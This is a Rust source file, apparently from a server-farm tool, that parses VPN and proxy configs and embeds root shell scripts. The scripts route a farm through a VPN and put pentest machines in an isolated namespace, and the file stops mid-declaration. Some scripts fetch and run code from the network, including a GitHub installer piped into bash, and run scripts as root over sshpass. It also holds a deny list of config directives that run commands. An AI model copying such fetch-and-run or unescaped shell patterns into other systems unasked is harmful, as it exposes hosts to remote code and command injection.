//! Outside VPNs the farm goes out through, and two-factor SSH on farm computers.
//!
//! Two VPN points, both on the main computer:
//! * `farm` — every computer of the farm goes out through it (the main computer's default
//!   route, and the farm network it routes); the farm's own LAN, k3s and the remote-access
//!   VPN stay direct. WireGuard, AmneziaWG (made for networks with DPI), OpenVPN, or a VPN
//!   client already installed there (NordVPN, Mullvad, ProtonVPN).
//! * `pentest` — only pentest systems (Kali, Parrot) go out through it: the tunnel lives in
//!   its own network namespace `pfpt`, so they have no other way out (if it falls, they are
//!   cut off instead of leaking). WireGuard or AmneziaWG.
//!
//! VLESS (Xray, Reality, XTLS-Vision, WebSocket, gRPC) runs through sing-box: a `vless://`
//! link becomes a sing-box config with a TUN interface named like the WireGuard one
//! (`pfvpn` for the farm, `pfpt` inside the pentest namespace), so the rest of the farm does
//! not see a difference. A sing-box outbound in JSON is taken as is.
//!
//! Uploaded configs lose PreUp/PostUp/PreDown/PostDown/SaveConfig lines: a config file
//! must not run commands as root on the farm.

use serde::{Deserialize, Serialize};

pub const NETNS: &str = "pfpt";

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Default)]
pub struct VpnUse {
    /// wireguard | amneziawg | openvpn | client
    pub kind: String,
    /// What the owner called it, the config's file name or the client (nordvpn…).
    pub name: String,
    /// Computer it runs on.
    pub node: String,
    /// Farm point only: farm computers lose the internet when the VPN is down.
    #[serde(default)]
    pub kill_switch: bool,
    pub since: u64,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Default)]
pub struct VpnSettings {
    #[serde(default)]
    pub farm: Option<VpnUse>,
    #[serde(default)]
    pub pentest: Option<VpnUse>,
    /// The configs themselves, so that the point moves with the main computer (never shown).
    #[serde(default)]
    pub secrets: std::collections::BTreeMap<String, VpnSecret>,
    /// Computers with a bridge to the pentest point (for /split with Kali/Parrot): their
    /// address on the bridge, 10.76.0.N.
    #[serde(default)]
    pub bridge: std::collections::BTreeMap<String, u8>,
}

/// The bridge from other computers to the pentest point (see deploy/pentest-bridge.sh).
pub const BRIDGE: &str = include_str!("../../../deploy/pentest-bridge.sh");
pub const BRIDGE_PORT: u16 = 51832;

/// Where a pentest /split may run: the computers that reach the pentest point, and the
/// VPN's DNS server.
#[derive(Debug, Clone, PartialEq, Default)]
pub struct PentestNet {
    pub nodes: Vec<String>,
    pub dns: String,
}

/// The bridge script in one mode, with its environment.
pub fn bridge_script(mode: &str, env: &[(&str, &str)]) -> String {
    let env: String = env.iter().map(|(k, v)| format!("export {k}='{v}'\n")).collect();
    format!("{env}set -- {mode}\n{BRIDGE}")
}

/// A free host number on the bridge (2…254) for a computer, the same one each time.
pub fn bridge_addr(map: &mut std::collections::BTreeMap<String, u8>, node: &str) -> Option<u8> {
    if let Some(n) = map.get(node) {
        return Some(*n);
    }
    let n = (2..=254u8).find(|n| !map.values().any(|v| v == n))?;
    map.insert(node.to_string(), n);
    Some(n)
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Default)]
pub struct VpnSecret {
    pub config: String,
    #[serde(default)]
    pub user: String,
    #[serde(default)]
    pub password: String,
}

/// What a config is: WireGuard, AmneziaWG (WireGuard plus junk/obfuscation keys), OpenVPN,
/// a VLESS link or a sing-box outbound (JSON).
pub fn kind_of(conf: &str) -> Option<&'static str> {
    let t = conf.trim();
    if t.starts_with("vless://") {
        return Some("vless");
    }
    if ["vmess://", "trojan://", "ss://", "hysteria2://", "hy2://"].iter().any(|p| t.starts_with(p)) {
        return Some("singbox");
    }
    if t.starts_with('{') && serde_json::from_str::<serde_json::Value>(t).is_ok_and(|v| v["type"].is_string()) {
        return Some("singbox");
    }
    let has = |k: &str| conf.lines().any(|l| l.trim().split('=').next().is_some_and(|x| x.trim().eq_ignore_ascii_case(k)));
    if conf.contains("[Interface]") && conf.contains("[Peer]") {
        if ["Jc", "Jmin", "Jmax", "S1", "S2", "H1", "H2", "H3", "H4"].iter().any(|k| has(k)) {
            return Some("amneziawg");
        }
        return Some("wireguard");
    }
    let words: Vec<&str> = conf.lines().filter_map(|l| l.split_whitespace().next()).collect();
    if words.contains(&"remote") && (words.contains(&"client") || words.contains(&"dev")) {
        return Some("openvpn");
    }
    None
}

/// The config without lines that would run commands as root.
pub fn clean(conf: &str, kind: &str) -> String {
    let bad_wg = ["preup", "postup", "predown", "postdown", "saveconfig"];
    let bad_ovpn = [
        "up",
        "down",
        "script-security",
        "route-up",
        "route-pre-down",
        "ipchange",
        "client-connect",
        "client-disconnect",
        "learn-address",
        "tls-verify",
        "auth-user-pass-verify",
        "plugin",
    ];
    conf.lines()
        .filter(|l| {
            let k = l.trim().split(['=', ' ', '\t']).next().unwrap_or("").to_lowercase();
            if kind == "openvpn" {
                !bad_ovpn.contains(&k.as_str())
            } else {
                !bad_wg.contains(&k.as_str())
            }
        })
        .collect::<Vec<_>>()
        .join("\n")
        + "\n"
}

/// `Key = value` of the [Interface] section, all values (Address may repeat or be a list).
pub fn iface_values(conf: &str, key: &str) -> Vec<String> {
    let mut inside = false;
    let mut out = vec![];
    for l in conf.lines() {
        let t = l.trim();
        if t.starts_with('[') {
            inside = t.eq_ignore_ascii_case("[Interface]");
            continue;
        }
        if !inside {
            continue;
        }
        if let Some((k, v)) = t.split_once('=') {
            if k.trim().eq_ignore_ascii_case(key) {
                out.extend(v.split(',').map(|x| x.trim().to_string()).filter(|x| !x.is_empty()));
            }
        }
    }
    out
}

pub fn validate(conf: &str, scope: &str) -> Result<&'static str, String> {
    if conf.len() > 64 * 1024 {
        return Err("the config is too big".into());
    }
    let kind = kind_of(conf).ok_or("not a WireGuard, AmneziaWG, OpenVPN config, vless:// link or sing-box outbound")?;
    if kind == "vless" || kind == "singbox" {
        outbound_of(conf)?;
        return Ok(kind);
    }
    if kind != "openvpn" {
        if !conf.contains("PrivateKey") || !conf.contains("Endpoint") {
            return Err("a WireGuard config needs PrivateKey and Endpoint".into());
        }
        let addrs = iface_values(conf, "Address");
        if addrs.is_empty() {
            return Err("a WireGuard config needs Address in [Interface]".into());
        }
        if addrs.iter().any(|a| !a.chars().all(|c| c.is_ascii_hexdigit() || ".:/".contains(c))) {
            return Err("Address: IP addresses only".into());
        }
    }
    if scope == "pentest" && kind == "openvpn" {
        return Err("the pentest point takes WireGuard or AmneziaWG (it lives in its own network namespace)".into());
    }
    Ok(kind)
}

/// %XX in a link's parts.
fn unpercent(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        if b[i] == b'%' && i + 2 < b.len() + 1 && i + 3 <= b.len() {
            if let Ok(v) = u8::from_str_radix(&s[i + 1..i + 3], 16) {
                out.push(v);
                i += 3;
                continue;
            }
        }
        out.push(if b[i] == b'+' { b' ' } else { b[i] });
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// A `vless://uuid@host:port?type=…&security=reality&pbk=…#name` link, or a sing-box outbound
/// in JSON, as the sing-box outbound tagged "proxy".
pub fn outbound_of(conf: &str) -> Result<serde_json::Value, String> {
    use serde_json::json;
    let t = conf.trim();
    if t.starts_with('{') {
        let mut v: serde_json::Value = serde_json::from_str(t).map_err(|e| format!("not valid JSON: {e}"))?;
        if !v["type"].is_string() || !v["server"].is_string() {
            return Err("a sing-box outbound needs \"type\" and \"server\"".into());
        }
        v["tag"] = json!("proxy");
        return Ok(v);
    }
    if let Some(b64) = t.strip_prefix("vmess://") {
        return vmess_outbound(b64);
    }
    let (scheme, rest) = t.split_once("://").ok_or("not a proxy link")?;
    let scheme = scheme.to_lowercase();
    let rest = rest.split('#').next().unwrap_or("");
    let (main, query) = rest.split_once('?').unwrap_or((rest, ""));
    let main = main.trim_end_matches('/');
    let (cred, hostport) = match main.rsplit_once('@') {
        Some((c, h)) => (unpercent(c), h.to_string()),
        // ss://BASE64(method:password@host:port)
        None if scheme == "ss" => {
            let d = b64_any(main).ok_or("the ss:// link is not base64")?;
            let (c, h) = d.rsplit_once('@').ok_or("the ss:// link has no @server")?;
            (c.to_string(), h.to_string())
        }
        None => return Err("the link has no user@server".into()),
    };
    let (host, port) = host_port(&hostport)?;
    let q: std::collections::HashMap<String, String> =
        query.split('&').filter_map(|kv| kv.split_once('=')).map(|(k, v)| (k.to_string(), unpercent(v))).collect();
    let get = |k: &str| q.get(k).map(String::as_str).filter(|v| !v.is_empty());
    let mut o = match scheme.as_str() {
        "vless" => {
            let uuid = cred;
            if uuid.len() < 8 || !uuid.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err("the link's user id (uuid) looks wrong".into());
            }
            let mut o = json!({ "type": "vless", "uuid": uuid });
            if get("flow").is_some_and(|f| f.starts_with("xtls-rprx-vision")) {
                o["flow"] = json!("xtls-rprx-vision");
            }
            o
        }
        "trojan" => json!({ "type": "trojan", "password": cred }),
        "ss" => {
            // SIP002: BASE64(method:password) or method:password in clear.
            let mc = if cred.contains(':') { cred.clone() } else { b64_any(&cred).ok_or("the ss:// user part is not base64")? };
            let (method, password) = mc.split_once(':').ok_or("the ss:// link has no method:password")?;
            if get("plugin").is_some() {
                return Err("ss:// with a plugin (obfs, v2ray-plugin) is not supported".into());
            }
            json!({ "type": "shadowsocks", "method": method, "password": password })
        }
        "hysteria2" | "hy2" => {
            let mut o = json!({ "type": "hysteria2", "password": cred, "tls": { "enabled": true, "server_name": get("sni").unwrap_or(&host) } });
            if get("insecure").is_some_and(|v| v == "1" || v == "true") {
                o["tls"]["insecure"] = json!(true);
            }
            if get("obfs") == Some("salamander") {
                o["obfs"] = json!({ "type": "salamander", "password": get("obfs-password").unwrap_or("") });
            }
            o["tag"] = json!("proxy");
            o["server"] = json!(host);
            o["server_port"] = json!(port);
            return Ok(o);
        }
        s => return Err(format!("{s}:// is not supported (vless, vmess, trojan, ss, hysteria2)")),
    };
    o["tag"] = json!("proxy");
    o["server"] = json!(host);
    o["server_port"] = json!(port);
    // Trojan is TLS unless the link says otherwise; Shadowsocks has none.
    let default_sec = if scheme == "trojan" { "tls" } else { "none" };
    let security = get("security").unwrap_or(default_sec);
    if scheme != "ss" && (security == "tls" || security == "reality") {
        o["tls"] = tls_of(&q, &host, security == "reality")?;
    }
    if scheme != "ss" {
        if let Some(tr) = transport_of(get("type").unwrap_or("tcp"), get("path"), get("host"), get("serviceName"))? {
            o["transport"] = tr;
        }
    }
    Ok(o)
}

fn host_port(hostport: &str) -> Result<(String, u16), String> {
    let (host, port) = if let Some(h) = hostport.strip_prefix('[') {
        let (h, p) = h.split_once("]:").ok_or("server [IPv6]:port expected")?;
        (h.to_string(), p)
    } else {
        let (h, p) = hostport.rsplit_once(':').ok_or("the link has no server port")?;
        (h.to_string(), p)
    };
    let port: u16 = port.parse().map_err(|_| "the server port is not a number")?;
    if host.is_empty() || !host.chars().all(|c| c.is_ascii_alphanumeric() || ".-:".contains(c)) {
        return Err("the server name looks wrong".into());
    }
    Ok((host, port))
}

fn b64_any(s: &str) -> Option<String> {
    use data_encoding::{BASE64, BASE64URL_NOPAD, BASE64_NOPAD};
    let t = s.trim();
    let bytes = BASE64
        .decode(t.as_bytes())
        .or_else(|_| BASE64_NOPAD.decode(t.trim_end_matches('=').as_bytes()))
        .or_else(|_| BASE64URL_NOPAD.decode(t.trim_end_matches('=').as_bytes()))
        .ok()?;
    String::from_utf8(bytes).ok()
}

fn tls_of(q: &std::collections::HashMap<String, String>, host: &str, reality: bool) -> Result<serde_json::Value, String> {
    use serde_json::json;
    let get = |k: &str| q.get(k).map(String::as_str).filter(|v| !v.is_empty());
    let mut tls = json!({
        "enabled": true,
        "server_name": get("sni").or(get("host")).unwrap_or(host),
        "utls": { "enabled": true, "fingerprint": get("fp").unwrap_or("chrome") }
    });
    if let Some(a) = get("alpn") {
        tls["alpn"] = json!(a.split(',').collect::<Vec<_>>());
    }
    if get("allowInsecure").or(get("insecure")).is_some_and(|v| v == "1" || v == "true") {
        tls["insecure"] = json!(true);
    }
    if reality {
        let pbk = get("pbk").ok_or("a Reality link needs pbk (the server's public key)")?;
        tls["reality"] = json!({ "enabled": true, "public_key": pbk, "short_id": get("sid").unwrap_or("") });
    }
    Ok(tls)
}

fn transport_of(kind: &str, path: Option<&str>, host: Option<&str>, service: Option<&str>) -> Result<Option<serde_json::Value>, String> {
    use serde_json::json;
    Ok(match kind {
        "tcp" | "raw" | "" => None,
        "ws" => {
            let mut tr = json!({ "type": "ws", "path": path.unwrap_or("/") });
            if let Some(h) = host {
                tr["headers"] = json!({ "Host": h });
            }
            Some(tr)
        }
        "grpc" => Some(json!({ "type": "grpc", "service_name": service.unwrap_or("") })),
        "httpupgrade" => Some(json!({ "type": "httpupgrade", "path": path.unwrap_or("/"), "host": host.unwrap_or("") })),
        "http" | "h2" => Some(json!({ "type": "http", "path": path.unwrap_or("/"), "host": host.map(|h| vec![h]).unwrap_or_default() })),
        "xhttp" | "splithttp" => {
            return Err("this link uses xhttp, which only Xray itself speaks: switch the server's inbound to tcp (Reality), ws or grpc".into());
        }
        t => return Err(format!("transport \"{t}\" is not supported (tcp, ws, grpc, httpupgrade, http)")),
    })
}

/// vmess://BASE64(JSON) in the v2rayN format.
fn vmess_outbound(b64: &str) -> Result<serde_json::Value, String> {
    use serde_json::json;
    let text = b64_any(b64.split('#').next().unwrap_or("")).ok_or("the vmess:// link is not base64")?;
    let v: serde_json::Value = serde_json::from_str(&text).map_err(|_| "the vmess:// link is not JSON inside")?;
    let s = |k: &str| match &v[k] {
        serde_json::Value::String(x) => x.clone(),
        serde_json::Value::Number(n) => n.to_string(),
        _ => String::new(),
    };
    let (host, port) = host_port(&format!("{}:{}", if s("add").contains(':') { format!("[{}]", s("add")) } else { s("add") }, s("port")))?;
    let uuid = s("id");
    if uuid.len() < 8 || !uuid.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
        return Err("the vmess link's id looks wrong".into());
    }
    let mut o = json!({ "type": "vmess", "tag": "proxy", "server": host, "server_port": port, "uuid": uuid,
        "security": if s("scy").is_empty() { "auto".to_string() } else { s("scy") }, "alter_id": s("aid").parse::<u32>().unwrap_or(0) });
    if s("tls") == "tls" {
        let sni = if s("sni").is_empty() { s("host") } else { s("sni") };
        let mut q = std::collections::HashMap::new();
        q.insert("sni".to_string(), sni);
        q.insert("alpn".to_string(), s("alpn"));
        q.insert("fp".to_string(), s("fp"));
        o["tls"] = tls_of(&q, &host, false)?;
    }
    let net = s("net");
    let (path, h) = (s("path"), s("host"));
    if let Some(tr) = transport_of(
        if net.is_empty() { "tcp" } else { &net },
        (!path.is_empty()).then_some(path.as_str()),
        (!h.is_empty()).then_some(h.as_str()),
        (!path.is_empty()).then_some(path.as_str()),
    )? {
        o["transport"] = tr;
    }
    Ok(o)
}

/// The sing-box config of a point: a TUN interface named like the WireGuard one, everything
/// out through the proxy. Farm: on the main computer's own routes, the farm's and private
/// networks direct; `kill` = strict routes. Pentest: the TUN lives in the pentest namespace.
pub fn singbox_config(outbound: &serde_json::Value, scope: &str, kill: bool) -> serde_json::Value {
    use serde_json::json;
    let private = ["10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16", "100.64.0.0/10", "169.254.0.0/16", "fc00::/7", "fe80::/10"];
    let mut tun = json!({
        "type": "tun",
        "tag": "tun",
        "address": ["172.19.0.1/30"],
        "mtu": 1400,
        "auto_route": true,
        "strict_route": kill || scope == "pentest",
    });
    let mut rules = vec![json!({ "action": "sniff" }), json!({ "protocol": "dns", "action": "hijack-dns" })];
    if scope == "pentest" {
        tun["interface_name"] = json!(NETNS);
        tun["netns"] = json!(NETNS);
    } else {
        tun["interface_name"] = json!("pfvpn");
        tun["route_exclude_address"] = json!(private);
        rules.push(json!({ "ip_is_private": true, "outbound": "direct" }));
    }
    json!({
        "log": { "level": "warn" },
        "dns": {
            "servers": [
                { "type": "tls", "tag": "remote", "server": "1.1.1.1", "detour": "proxy" },
                { "type": "local", "tag": "local" }
            ],
            "final": "remote"
        },
        "inbounds": [tun],
        "outbounds": [outbound, { "type": "direct", "tag": "direct" }],
        "route": { "auto_detect_interface": true, "default_domain_resolver": "local", "final": "proxy", "rules": rules }
    })
}

/// sing-box, pinned: the config format above is written for it.
pub const SINGBOX_VERSION: &str = "1.14.4";

/// A VLESS / sing-box point. Env: SCOPE (farm|pentest), KILL, SBV; stdin: the link, "---", the config.
pub const SINGBOX_UP: &str = r#"
set -e
D=/etc/pf/vpn; mkdir -p $D; chmod 700 $D
B=/usr/local/bin/sing-box
if ! $B version 2>/dev/null | grep -q " $SBV"; then
  A=$(uname -m); case "$A" in x86_64) A=amd64;; aarch64|arm64) A=arm64;; armv7l) A=armv7;; esac
  T=$(mktemp -d)
  curl -fsSL "https://github.com/SagerNet/sing-box/releases/download/v$SBV/sing-box-$SBV-linux-$A.tar.gz" | tar xz -C "$T"
  install -m 755 "$T/sing-box-$SBV-linux-$A/sing-box" $B; rm -rf "$T"
fi
IN=$(cat)
L=pfvpn; [ "$SCOPE" = pentest ] && L=pfpt
(umask 077; printf '%s\n' "$IN" | sed '/^---$/,$d' > $D/$L.vless; printf '%s\n' "$IN" | sed '1,/^---$/d' > $D/sb-$L.json)
U=pf-vless-$SCOPE
systemctl stop $U 2>/dev/null || true; systemctl reset-failed $U 2>/dev/null || true
if [ "$SCOPE" = farm ]; then
  ip link show pfvpn >/dev/null 2>&1 && { wg-quick down pfvpn 2>/dev/null || awg-quick down pfvpn 2>/dev/null || ip link del pfvpn 2>/dev/null || true; }
  [ -f /run/pfvpn.pid ] && { kill "$(cat /run/pfvpn.pid)" 2>/dev/null || true; rm -f /run/pfvpn.pid; }
  nft delete table inet pf_vpn 2>/dev/null || true
else
  ip netns add pfpt 2>/dev/null || true
  ip -n pfpt link del pfpt 2>/dev/null || true
  ip -n pfpt link set lo up
  mkdir -p /etc/netns/pfpt; echo "nameserver 172.19.0.2" > /etc/netns/pfpt/resolv.conf
fi
$B check -c $D/sb-$L.json
systemd-run --unit=$U --property=Restart=always --property=RestartSec=3 $B run -c $D/sb-$L.json >/dev/null
for i in $(seq 1 25); do
  if [ "$SCOPE" = farm ]; then ip link show pfvpn >/dev/null 2>&1 && break; else ip -n pfpt link show pfpt >/dev/null 2>&1 && break; fi
  sleep 1
done
if [ "$SCOPE" = farm ]; then ok=$(ip link show pfvpn >/dev/null 2>&1 && echo y || true); else ok=$(ip -n pfpt link show pfpt >/dev/null 2>&1 && echo y || true); fi
[ "$ok" = y ] || { journalctl -u $U -n 20 --no-pager 2>/dev/null; exit 4; }
if [ "$SCOPE" = farm ]; then
  NETS=$( (cat /etc/pf/remote.routes 2>/dev/null; ip -4 route | awk '/^10\.77\.0\.0\/24/{print $1}') | tr ' ' '\n' | grep -v '^$' | sort -u | tr '\n' ',' | sed 's/,$//')
  if [ -n "$NETS" ]; then
    nft -f - <<NFT
table inet pf_vpn {
  chain postrouting { type nat hook postrouting priority 100; policy accept; ip saddr { $NETS } oifname "pfvpn" masquerade; }
  chain forward { type filter hook forward priority 0; policy accept; $( [ "$KILL" = 1 ] && echo "ip saddr { $NETS } ip daddr != { $NETS, 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16 } oifname != \"pfvpn\" drop;" ) }
}
NFT
  fi
fi
echo "up: vless ($SCOPE)"
"#;

/// Sets up an Xray VLESS + Reality server on a VPS of the owner's (run there as root) and
/// prints "LINK vless://…". Env: VPORT (443), SNI (the site Reality looks like).
pub const XRAY_SERVER: &str = r#"
set -e
export DEBIAN_FRONTEND=noninteractive
command -v curl >/dev/null || { apt-get update -qq && apt-get install -y -qq curl; } || yum install -y -q curl
command -v openssl >/dev/null || apt-get install -y -qq openssl >/dev/null 2>&1 || true
bash -c "$(curl -fsSL https://github.com/XTLS/Xray-install/raw/main/install-release.sh)" @ install >/dev/null
X=/usr/local/bin/xray
UUID=$($X uuid)
K=$($X x25519)
PRIV=$(echo "$K" | sed -n 's/^Private[ _]*[Kk]ey: *//p' | head -1)
PUB=$(echo "$K" | sed -n -e 's/^Public[ _]*[Kk]ey: *//p' -e 's/^Password: *//p' | head -1)
[ -n "$PRIV" ] && [ -n "$PUB" ] || { echo "xray x25519 gave no keys: $K"; exit 3; }
SID=$(openssl rand -hex 8 2>/dev/null || head -c8 /dev/urandom | od -An -tx1 | tr -d ' \n')
SNI=${SNI:-www.microsoft.com}; P=${VPORT:-443}
mkdir -p /usr/local/etc/xray
cat > /usr/local/etc/xray/config.json <<XRAYCONF
{
  "log": { "loglevel": "warning" },
  "inbounds": [{
    "listen": "0.0.0.0", "port": $P, "protocol": "vless",
    "settings": { "clients": [{ "id": "$UUID", "flow": "xtls-rprx-vision" }], "decryption": "none" },
    "streamSettings": { "network": "tcp", "security": "reality",
      "realitySettings": { "dest": "$SNI:443", "serverNames": ["$SNI"], "privateKey": "$PRIV", "shortIds": ["$SID"] } }
  }],
  "outbounds": [{ "protocol": "freedom" }]
}
XRAYCONF
systemctl enable xray >/dev/null 2>&1 || true
systemctl restart xray
sleep 2; systemctl is-active --quiet xray || { journalctl -u xray -n 20 --no-pager; exit 4; }
command -v ufw >/dev/null && ufw allow "$P/tcp" >/dev/null 2>&1 || true
IP=$(curl -4 -fsS --max-time 8 https://api.ipify.org 2>/dev/null || hostname -I | awk '{print $1}')
echo "LINK vless://$UUID@$IP:$P?encryption=none&flow=xtls-rprx-vision&security=reality&sni=$SNI&fp=chrome&pbk=$PUB&sid=$SID&type=tcp#pentaframe"
"#;

/// Runs [`XRAY_SERVER`] on a VPS over SSH from the main computer. Env: HOST, PORT, LOGIN,
/// VPORT, SNI; stdin: the password line, then the server script.
pub const XRAY_OVER_SSH: &str = r#"
set -e
command -v sshpass >/dev/null || apt-get -o DPkg::Lock::Timeout=180 install -y -qq sshpass openssh-client >/dev/null
IFS= read -r SSHPASS; export SSHPASS
R=$(mktemp); trap 'rm -f "$R"' EXIT; cat > "$R"
sshpass -e ssh -o StrictHostKeyChecking=accept-new -o ConnectTimeout=20 -p "$PORT" "$LOGIN@$HOST" \
  "VPORT='$VPORT' SNI='$SNI' sh -c 'if [ \"\$(id -u)\" = 0 ]; then exec bash -s; else exec sudo -n -E bash -s; fi'" < "$R"
"#;

pub const CLIENTS: &[(&str, &str, &str)] = &[
    ("nordvpn", "nordvpn connect", "nordvpn disconnect"),
    ("mullvad", "mullvad connect", "mullvad disconnect"),
    ("protonvpn", "protonvpn connect --fastest", "protonvpn disconnect"),
    ("expressvpn", "expressvpn connect", "expressvpn disconnect"),
    ("windscribe", "windscribe connect", "windscribe disconnect"),
];

/// Looks for VPNs already on the computer: config files and installed clients.
/// Prints "config <kind> <path>" and "client <name>" lines.
pub const DETECT: &str = r#"
for f in /etc/wireguard/*.conf /etc/amnezia/amneziawg/*.conf /etc/openvpn/client/*.conf /etc/openvpn/*.conf /etc/openvpn/*.ovpn /root/*.ovpn /root/*.conf; do
  [ -f "$f" ] || continue
  case "$f" in */pf-remote*|*/pfvpn.conf) continue;; esac
  if grep -q '^\[Interface\]' "$f" 2>/dev/null; then
    if grep -Eq '^(Jc|Jmin|S1|H1)[[:space:]]*=' "$f"; then echo "config amneziawg $f"; else echo "config wireguard $f"; fi
  elif grep -Eq '^remote[[:space:]]' "$f" 2>/dev/null; then echo "config openvpn $f"; fi
done
for c in nordvpn mullvad protonvpn expressvpn windscribe; do command -v "$c" >/dev/null 2>&1 && echo "client $c"; done
for i in $(ip -o link show 2>/dev/null | awk -F': ' '{print $2}' | cut -d@ -f1); do
  case "$i" in pf-remote|pfvpn|pfpt|lo|flannel*|cni*|veth*) continue;; esac
  t=$(ip -d link show "$i" 2>/dev/null | sed -n '3p' | awk '{print $1}')
  case "$t" in wireguard|amneziawg|tun) echo "running $t $i";; esac
done
true
"#;

/// Brings the farm point up. Env: KIND, KILL (1/0); stdin: the cleaned config (or the client name).
pub const FARM_UP: &str = r#"
set -e
D=/etc/pf/vpn; mkdir -p $D; chmod 700 $D
NETS=$( (cat /etc/pf/remote.routes 2>/dev/null; ip -4 route | awk '/^10\.77\.0\.0\/24/{print $1}') | tr ' ' '\n' | grep -v '^$' | sort -u | tr '\n' ',' | sed 's/,$//')
# wg-quick reads its configs from /etc/wireguard (AppArmor on Ubuntu allows only there).
WG=/etc/wireguard/pfvpn.conf; AWG=/etc/amnezia/amneziawg/pfvpn.conf
down() {
  systemctl stop pf-vless-farm 2>/dev/null || true
  ip link show pfvpn >/dev/null 2>&1 && { wg-quick down pfvpn 2>/dev/null || awg-quick down pfvpn 2>/dev/null || ip link del pfvpn 2>/dev/null || true; }
  [ -f /run/pfvpn.pid ] && { kill "$(cat /run/pfvpn.pid)" 2>/dev/null || true; rm -f /run/pfvpn.pid; }
  nft delete table inet pf_vpn 2>/dev/null || true
}
down
case "$KIND" in
  wireguard)
    command -v wg-quick >/dev/null || apt-get -o DPkg::Lock::Timeout=180 install -y -qq wireguard-tools >/dev/null
    mkdir -p /etc/wireguard; (umask 077; cat > $WG); wg-quick up pfvpn ;;
  amneziawg)
    command -v awg-quick >/dev/null || { echo "AmneziaWG is not installed on this computer: https://github.com/amnezia-vpn/amneziawg-linux-kernel-module (or amneziawg-go)"; exit 3; }
    mkdir -p /etc/amnezia/amneziawg; (umask 077; cat > $AWG); awg-quick up pfvpn ;;
  openvpn)
    command -v openvpn >/dev/null || apt-get -o DPkg::Lock::Timeout=180 install -y -qq openvpn >/dev/null
    (umask 077; cat > $D/pfvpn.ovpn)
    A=""; [ -s $D/pfvpn.auth ] && A="--auth-user-pass $D/pfvpn.auth"
    openvpn --config $D/pfvpn.ovpn $A --dev pfvpn --dev-type tun --daemon pf-vpn --writepid /run/pfvpn.pid --log /var/log/pf-vpn.log
    for i in $(seq 1 30); do ip link show pfvpn >/dev/null 2>&1 && break; sleep 1; done
    ip link show pfvpn >/dev/null 2>&1 || { tail -n 15 /var/log/pf-vpn.log; exit 4; } ;;
  client)
    read -r C; $C ;;
esac
IF=pfvpn; [ "$KIND" = client ] && IF=$(ip -o link show | awk -F': ' '/nordlynx|wg-mullvad|proton|tun/{print $2; exit}' | cut -d@ -f1)
if [ -n "$NETS" ] && [ -n "$IF" ]; then
  nft -f - <<NFT
table inet pf_vpn {
  chain postrouting { type nat hook postrouting priority 100; policy accept; ip saddr { $NETS } oifname "$IF" masquerade; }
  chain forward { type filter hook forward priority 0; policy accept; $( [ "$KILL" = 1 ] && echo "ip saddr { $NETS } ip daddr != { $NETS, 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16 } oifname != \"$IF\" drop;" ) }
}
NFT
fi
echo "up: $KIND"; ip -4 addr show dev "${IF:-pfvpn}" 2>/dev/null | awk '/inet /{print "address", $2}'
"#;

pub const FARM_DOWN: &str = r#"
D=/etc/pf/vpn
systemctl stop pf-vless-farm 2>/dev/null || true
ip link show pfvpn >/dev/null 2>&1 && { wg-quick down pfvpn 2>/dev/null || awg-quick down pfvpn 2>/dev/null || ip link del pfvpn 2>/dev/null || true; }
[ -f /run/pfvpn.pid ] && { kill "$(cat /run/pfvpn.pid)" 2>/dev/null || true; rm -f /run/pfvpn.pid; }
[ -n "$CLIENT_DOWN" ] && $CLIENT_DOWN 2>/dev/null || true
nft delete table inet pf_vpn 2>/dev/null || true
rm -f /etc/wireguard/pfvpn.conf /etc/amnezia/amneziawg/pfvpn.conf $D/pfvpn.ovpn $D/pfvpn.auth $D/pfvpn.vless $D/sb-pfvpn.json
echo down
"#;

/// The pentest point: the tunnel moved into its own namespace. Env: KIND (wireguard|amneziawg),
/// ADDRS (space separated), DNS, MTU; stdin: the cleaned config.
pub const PENTEST_UP: &str = r#"
set -e
systemctl stop pf-vless-pentest 2>/dev/null || true
D=/etc/pf/vpn; mkdir -p $D; chmod 700 $D
T=wg; LT=wireguard
if [ "$KIND" = amneziawg ]; then T=awg; LT=amneziawg; command -v awg >/dev/null || { echo "AmneziaWG is not installed on this computer"; exit 3; }; fi
command -v wg >/dev/null || [ "$T" = awg ] || apt-get -o DPkg::Lock::Timeout=180 install -y -qq wireguard-tools >/dev/null
(umask 077; cat > $D/pfpt.conf)
# What wg setconf takes: the config without the wg-quick keys, kept where wg may read
# (AppArmor on Ubuntu lets wg/awg open configs only under their own folder).
W=/etc/wireguard/pfpt.wg; [ "$T" = awg ] && W=/etc/amnezia/amneziawg/pfpt.wg
mkdir -p "$(dirname $W)"
(umask 077; awk '/^[ \t]*\[/{sec=tolower($0)} { l=tolower($0); if (sec ~ /interface/ && l ~ /^[ \t]*(address|dns|mtu|table|preup|postup|predown|postdown|saveconfig)[ \t]*=/) next; print }' $D/pfpt.conf > $W)
ip netns add pfpt 2>/dev/null || true
ip -n pfpt link del pfpt 2>/dev/null || true; ip link del pfpt 2>/dev/null || true
ip link add pfpt type $LT
$T setconf pfpt $W
ip link set pfpt netns pfpt
for a in $ADDRS; do ip -n pfpt addr add "$a" dev pfpt; done
ip -n pfpt link set lo up
ip -n pfpt link set pfpt mtu "${MTU:-1420}" up
ip -n pfpt route add default dev pfpt
case "$ADDRS" in *:*) ip -n pfpt -6 route add default dev pfpt 2>/dev/null || true;; esac
mkdir -p /etc/netns/pfpt; echo "nameserver ${DNS:-1.1.1.1}" > /etc/netns/pfpt/resolv.conf
echo "up: pentest point"; ip -n pfpt -4 addr show dev pfpt | awk '/inet /{print "address", $2}'
"#;

pub const PENTEST_DOWN: &str = r#"
systemctl stop pf-vless-pentest 2>/dev/null || true
ip netns del pfpt 2>/dev/null || true
rm -f /etc/pf/vpn/pfpt.vless /etc/pf/vpn/sb-pfpt.json /etc/pf/vpn/pfpt.conf /etc/wireguard/pfpt.wg /etc/amnezia/amneziawg/pfpt.wg
echo down
"#;

/// "up" when the point's interface is there.
pub const FARM_ALIVE: &str =
